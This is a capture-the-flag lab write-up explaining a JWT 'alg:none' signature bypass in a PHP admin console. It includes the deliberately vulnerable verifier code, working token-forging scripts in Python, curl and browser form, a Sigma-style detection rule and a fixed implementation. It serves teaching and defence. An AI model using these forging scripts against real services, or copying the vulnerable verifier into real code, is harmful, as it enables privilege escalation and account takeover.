# Writeup - Aegis Lab 05 · JWT `alg:none` Bypass (Cobalt Console)

> **Spoiler warning.** This document is the complete solution walkthrough. Try the lab first - the application itself contains progressive hints.

| Field | Value |
|---|---|
| Target | Cobalt Console (PHP 8.1+, no framework, no database, no Composer) |
| Vulnerability | JWT signature bypass via attacker-controlled `alg: none` (CWE-347, CWE-345) |
| Entry points | `POST /api/login.php`, `GET /api/me.php`, `GET /admin.php` |
| Token transport | `auth_token` cookie or `Authorization: Bearer <token>` |
| Secret locations | `storage/flag.txt` (flag) and `storage/jwt_secret.txt` (HMAC secret), outside `public/` |
| Flag format | `FLAG{jwt_<32 hex characters>}` (generated at runtime) |
| Default URL | `http://127.0.0.1:8085` |

---

## 1. Summary

Cobalt Console signs and verifies JSON Web Tokens with a hand-rolled pure-PHP implementation in `src/Jwt.php`. During verification, the class reads the `alg` value from the token header and treats `none` as a legitimate algorithm:

```php
$alg = strtolower((string) ($header['alg'] ?? ''));

// VULNERABLE (Aegis Lab 05):
if ($alg === 'none') {
    return $payload;
}
```

That early return happens **before** the HMAC-SHA256 signature check and **before** the `exp` check. An attacker can therefore take the claims from a normal guest session, change `role` from `guest` to `admin`, strip the signature segment completely, and present the unsigned token to `/admin.php`. The verifier accepts it, the admin console unlocks, and the root flag from `storage/flag.txt` is rendered.

The signing secret in `storage/jwt_secret.txt` is never needed, never leaked, and never cracked.

---

## 2. Reconnaissance

### 2.1 Map the application

The landing page at <http://127.0.0.1:8085/> describes a developer API console with a demo account (`guest` / `guest123`) and the following entry points:

| Route | Method | Purpose |
|---|---|---|
| `/login.php` | GET / POST | HTML sign-in; sets the `auth_token` cookie on success |
| `/dashboard.php` | GET | Shows verified claims and a raw JWT inspector (requires a valid token) |
| `/admin.php` | GET | Root admin console; requires `role=admin`, otherwise `401` (no token) or `403` (wrong role) |
| `/api/login.php` | POST | Form-encoded or JSON credentials → returns `{token, token_type, expires_in, claims}` |
| `/api/me.php` | GET | Returns the claims of a valid cookie or Bearer token, or `401` |
| `/submit.php` | GET / POST | Flag verification form |
| `/logout.php` | GET | Clears the `auth_token` cookie |

### 2.2 Sign in as the guest developer

The API is the quickest way to obtain and inspect a token:

```bash
curl -s -X POST http://127.0.0.1:8085/api/login.php \
  -d 'username=guest&password=guest123'
```

The response has the shape:

```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJndWVzdCIsIm5hbWUiOiJHdWVzdCBEZXZlbG9wZXIiLCJyb2xlIjoiZ3Vlc3QiLCJpYXQiOjE3NjcyMjU2MDAsImV4cCI6MTc2NzIyOTIwMH0.<signature>",
  "token_type": "Bearer",
  "expires_in": 3600,
  "claims": {
    "sub": "guest",
    "name": "Guest Developer",
    "role": "guest",
    "iat": 1767225600,
    "exp": 1767229200
  }
}
```

(Timestamps are illustrative; each login uses the current time and a one-hour TTL.)

The same credentials work on the HTML form at `/login.php`, which sets the token in an `HttpOnly`, `SameSite=Lax` cookie named `auth_token`.

Use the guest token against the API and the admin console:

```bash
GUEST='<token from /api/login.php>'

curl -s http://127.0.0.1:8085/api/me.php -H "Authorization: Bearer $GUEST"
# {"sub":"guest","name":"Guest Developer","role":"guest","iat":...,"exp":...}

curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8085/admin.php \
  -H "Cookie: auth_token=$GUEST"
# 403
```

`/admin.php` returns `403` because the verified token carries `role=guest`.

### 2.3 Review the source (white-box)

Open `src/Jwt.php`, `src/Auth.php`, `public/admin.php` and `public/api/login.php`. Key findings:

- `src/bootstrap.php` defines `FLAG_PATH = storage/flag.txt` and `JWT_SECRET_PATH = storage/jwt_secret.txt`, both outside the `public/` document root.
- `src/Jwt.php` is a dependency-free JWS implementation: base64url helpers, `issue()` for HS256 tokens, `verify()` for validation and `decodeParts()` for the dashboard inspector.
- `Jwt::verify()` (line 115 onward) splits the token on `.`, requires exactly three parts, base64url-decodes header and payload, then reads `$header['alg']`.
- If `strtolower($header['alg']) === 'none'`, `verify()` immediately returns `$payload`.
- For `hs256`, it recomputes `hash_hmac('sha256', "$encodedHeader.$encodedPayload", self::secret(), true)`, compares with `hash_equals()`, and only then checks `exp`.
- `src/Auth.php` extracts the token from `$_COOKIE['auth_token']` first and falls back to an `Authorization: Bearer ...` header. Both feed the same `Jwt::verify()`.
- `public/admin.php` calls `current_claims()`; if `$claims['role'] !== 'admin'` it returns `403`. When the role matches, it reads `Flag::get()` from `storage/flag.txt` and prints it inside `<code id="root-flag">`.
- The `guest` account is the only credential pair accepted by `valid_guest_credentials()`; it always issues `role=guest`.

### 2.4 Decode the token

JWTs are three base64url segments separated by dots: `header.payload.signature`. Base64url is just URL-safe base64 without `=` padding - it is trivially reversible.

```python
import base64, json

token = "<paste the guest token>"
for label, segment in zip(("header", "payload"), token.split(".")[:2]):
    raw = base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))
    print(label, json.loads(raw))
```

Expected output:

```text
header {'alg': 'HS256', 'typ': 'JWT'}
payload {'sub': 'guest', 'name': 'Guest Developer', 'role': 'guest', 'iat': 1767225600, 'exp': 1767229200}
```

The dashboard (`/dashboard.php`) shows the same data in its token inspector. The claims are readable by anyone; the signature is the only thing that proves the server issued them.

---

## 3. The vulnerability

`Jwt::verify()` in the vulnerable build:

```php
$alg = strtolower((string) ($header['alg'] ?? ''));

if ($alg === 'none') {
    return $payload;
}

if ($alg !== 'hs256') {
    return null;
}

$expected = self::b64urlEncode(
    hash_hmac('sha256', "$encodedHeader.$encodedPayload", self::secret(), true)
);

if (!hash_equals($expected, $signature)) {
    return null;
}

if (array_key_exists('exp', $payload)) {
    if (!is_numeric($payload['exp'])) {
        return null;
    }

    if (time() >= (int) $payload['exp']) {
        return null;
    }
}
```

| Flaw | Consequence |
|---|---|
| The verifier trusts the attacker-controlled header `alg` | The attacker chooses which verification routine runs |
| `alg: none` returns `$payload` early | No HMAC computation, no signature comparison, no secret needed |
| The early return precedes the `exp` check | Unsigned tokens without `exp` (or with an expired one) are accepted |
| Only the `role` claim decides admin access | Forging one string claim (`role=admin`) grants root scope |
| No server-side identity/role lookup | There is nothing outside the token to contradict the forged claim |

Note that the header value is lowercased, so `none`, `None`, `NONE` and `nOnE` all hit the vulnerable branch. The handler accepts exactly three dot-separated segments, so an unsigned token still needs the trailing dot: `header.payload.`.

---

## 4. Exploitation

### 4.1 Forge the token

Take the guest claims and change `role` to `admin`. Build a header with `alg: none`, base64url-encode both JSON objects, join with a dot and leave the signature empty:

```python
import base64, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "role": "admin"}

token = (
    b64url(json.dumps(header, separators=(",", ":")).encode())
    + "."
    + b64url(json.dumps(payload, separators=(",", ":")).encode())
    + "."
)
print(token)
```

Output:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

Segment breakdown:

| Segment | Decoded value |
|---|---|
| `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0` | `{"alg":"none","typ":"JWT"}` |
| `eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9` | `{"sub":"admin","role":"admin"}` |
| *(empty)* | no signature - the token ends with `.` |

You can also keep all of the guest claims (`name`, `iat`, `exp`, ...) and only flip `role`; that is what the automated exploit does. Because the `none` branch returns before the expiry check, the timestamps do not matter, but keeping them makes the token look ordinary in logs.

### 4.2 Use the forged token

`/api/me.php` confirms the verifier accepted it through the Bearer path:

```bash
TOKEN='eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.'

curl -s http://127.0.0.1:8085/api/me.php -H "Authorization: Bearer $TOKEN"
# {"sub":"admin","role":"admin"}
```

`/admin.php` reads the same token from the `auth_token` cookie (an `Authorization: Bearer` header works too) and renders the flag:

```bash
curl -s http://127.0.0.1:8085/admin.php -H "Cookie: auth_token=$TOKEN" \
  | grep -oE 'FLAG\{jwt_[0-9a-f]{32}\}'
# FLAG{jwt_<32 hex characters>}
```

The full admin page returns `200` with “Root access granted” and the flag in `<code id="root-flag">`.

### 4.3 Browser / DevTools

The guest cookie is `HttpOnly`, so JavaScript cannot read it, but the admin console only cares about the value sent in the `auth_token` cookie:

1. Sign out at `/logout.php` so the old cookie is cleared.
2. Open DevTools → Console on `http://127.0.0.1:8085/` and set the forged cookie:

   ```js
   document.cookie = "auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.; path=/";
   ```

3. Navigate to <http://127.0.0.1:8085/admin.php>. The root flag is displayed.
4. Submit it at <http://127.0.0.1:8085/submit.php>.

(Using curl, the provided exploit, or an intercepting proxy to replace the cookie/header works equally well.)

### 4.4 Automated exploit

`solution/exploit.py` uses only the Python standard library. It logs in as the guest, decodes the issued token payload, flips `role` to `admin`, forges an unsigned `alg:none` token, verifies acceptance against `/api/me.php` with a Bearer header, fetches the flag from `/admin.php` with the `auth_token` cookie, and optionally submits it:

```bash
python3 solution/exploit.py --url http://127.0.0.1:8085 --submit
```

```text
[*] Target  : http://127.0.0.1:8085
[*] Guest   : POST /api/login.php -> HS256 token (role=guest)
[*] Forged  : alg=none token with role=admin (empty signature)
[+] /api/me.php accepted the forged token (role=admin)
[+] Flag recovered: FLAG{jwt_...}
[+] Submission : accepted
```

Useful flags:

| Flag | Effect |
|---|---|
| `--url URL` | Target base URL (default `http://127.0.0.1:8085`) |
| `--submit` | POST the recovered flag to `/submit.php` and check acceptance |
| `--json` | Emit a single JSON line (used by the E2E test) |

### 4.5 Python standalone reproduction

The whole chain in one stdlib-only script (no helper files):

```python
import base64, json, re, urllib.parse, urllib.request

BASE = "http://127.0.0.1:8085"
b64 = lambda data: base64.urlsafe_b64encode(data).rstrip(b"=").decode()

login_data = urllib.parse.urlencode({"username": "guest", "password": "guest123"}).encode()
login = json.load(urllib.request.urlopen(f"{BASE}/api/login.php", data=login_data))

segment = login["token"].split(".")[1]
claims = json.loads(base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4)))
claims["role"] = "admin"

token = (
    b64(b'{"alg":"none","typ":"JWT"}')
    + "."
    + b64(json.dumps(claims, separators=(",", ":")).encode())
    + "."
)

request = urllib.request.Request(f"{BASE}/admin.php", headers={"Cookie": f"auth_token={token}"})
html = urllib.request.urlopen(request).read().decode()
print(re.search(r"FLAG\{jwt_[0-9a-f]{32}\}", html).group(0))
```

---

## 5. Why it works

1. **The token chooses its own verification algorithm.** `alg` lives in the header, which is attacker-controlled data. A verifier must select the algorithm from server-side configuration and only *check* that the token header matches the pinned value.
2. **The `none` branch fails open.** RFC 7515 defines `none` for unsecured JWTs, and an application can choose to accept them in closed, trusted contexts. A general-purpose verifier must never accept `none` unless explicitly configured to do so. Here it is accepted blindly.
3. **Early return skips two checks.** Returning `$payload` before recomputing the HMAC bypasses signature verification; returning before the `exp` block also bypasses expiry. A forged token needs no valid timestamp and no signature.
4. **Authorization is derived solely from the token.** `public/admin.php` checks `$claims['role'] === 'admin'`. Since claims are accepted without proof of origin, any value can be asserted. There is no server-side session, role table or account lookup to compare against.
5. **No cryptographic secret is required.** This is not a brute-force or algorithm-confusion attack against HS256; it simply removes the signature and asks the verifier to skip checking. That makes exploitation trivial and reliable.

### Real-world impact

The same bug pattern has appeared in real JWT libraries and applications (for example CVE-2015-9235 in early `jsonwebtoken` releases, and multiple 2018-2022 advisories where libraries accepted `alg: none` or attacker-selected algorithms). Consequences go beyond one admin page:

- Privilege escalation from any low-privileged or demo account to admin.
- Account takeover by changing `sub` or `email` claims.
- Forged password-reset, invitation or SSO assertions when JWTs back those flows.
- Bypass of rate limits, quotas or paid features tied to token claims.

---

## 6. Dynamic flag and secret lifecycle

```text
first request / php scripts/reset.php
        |
        +-- Flag::rotate()       -> storage/flag.txt        FLAG{jwt_<32 hex>}  (mode 0640)
        +-- Jwt::rotateSecret()  -> storage/jwt_secret.txt  64 hex chars        (mode 0600)
        |
        +-- POST /api/login.php  -> Jwt::issue(guest claims) signs with jwt_secret.txt
        |                           -> auth_token cookie / Bearer token
        |
        +-- GET /admin.php       -> Jwt::verify(token)
        |                           vulnerable: alg=none returns claims untouched
        |                           -> role === admin -> renders Flag::get()
        |
        +-- POST /submit.php     -> Flag::verify($candidate) -> hash_equals(current, candidate)
```

- `php scripts/reset.php` rotates **both** the flag and the HMAC secret.
- The old flag is rejected immediately by `/submit.php`.
- Previously issued HS256 tokens stop verifying immediately (`401`), because their signature no longer matches the new secret.
- The `alg:none` exploit keeps working after every reset: the vulnerable branch returns before reading the secret or checking `exp`.
- Verification is constant-time (`hash_equals`), and `/submit.php` never reveals the expected flag.
- The PHP server runs with `opcache.enable=0` so rotations are visible on the very next request.

---

## 7. Detection & logging ideas

If Cobalt Console were a production service, useful detection signals would include:

- Any token whose decoded header has `"alg":"none"` (case-insensitive) or whose signature segment is empty (token ends with `.`).
- A JWT header present in `Authorization` or `auth_token` that fails base64url decoding, has an unexpected `typ`, or carries algorithms outside the allow-list (`HS256` only here).
- Claims mismatch: a token with `role=admin` whose `sub` maps to a non-admin or guest account in the server-side user store.
- Sequences of `403` or `401` responses followed by `200` on `/admin.php` from the same client, or unusual `sub` values in admin scope.
- Rejections logged by the verifier with a reason (`bad_alg`, `bad_signature`, `expired`) emitted as structured telemetry - never log the full token or the signing secret.

Because header JSON formatting and base64url padding can vary, prefer decoding the token in a trusted middleware/logger and inspecting `header.alg` rather than matching only one byte string. As a coarse edge signal, the common encoding of `{"alg":"none"...` starts with `eyJhbGciOiJub25l`.

Example Sigma-style logic (pseudo):

```yaml
title: JWT alg none token observed
logsource: { category: webserver }
detection:
  selection:
    jwt_header_alg: 'none'        # decoded from Authorization / auth_token
  condition: selection
level: high
```

Also alert on clusters of tokens with empty signatures (`token|endswith: '.'`) or algorithm values other than the configured `HS256`.

---

## 8. Remediation preview

Do not dispatch on the token's `alg`. Pin the algorithm in server code, reject empty signatures, and verify the signature before trusting claims:

```php
// Fixed: algorithm pinned server-side, signature mandatory.
if (($header['alg'] ?? null) !== 'HS256') {
    return null;
}

if ($signature === '') {
    return null;
}

$expected = self::b64urlEncode(
    hash_hmac('sha256', "$encodedHeader.$encodedPayload", self::secret(), true)
);

if (!hash_equals($expected, $signature)) {
    return null;
}

// exp is required and checked only after the signature is valid.
if (!array_key_exists('exp', $payload) || !is_int($payload['exp']) || time() >= $payload['exp']) {
    return null;
}
```

A complete drop-in fixed implementation lives in [`fixed/Jwt.php`](fixed/Jwt.php). See [`REMEDIATION.md`](REMEDIATION.md) for the full vulnerable-vs-fixed diff, defence-in-depth controls and regression tests.

---

## 9. References

- RFC 7515 - JSON Web Signature (JWS), including the unsecured `alg: none` mode
- RFC 7519 - JSON Web Token (JWT)
- OWASP - JSON Web Token (JWT) Cheat Sheet and Web Security Testing Guide (JWT attacks)
- PortSwigger Web Security Academy - JWT attacks (accepting arbitrary signatures, `alg:none`)
- CWE-347: Improper Verification of Cryptographic Signature
- CWE-345: Insufficient Verification of Data Authenticity
- CVE-2015-9235 - `jsonwebtoken` algorithm confusion / `alg:none` acceptance
- Auth0 - Critical vulnerabilities in JSON Web Token libraries (2015)
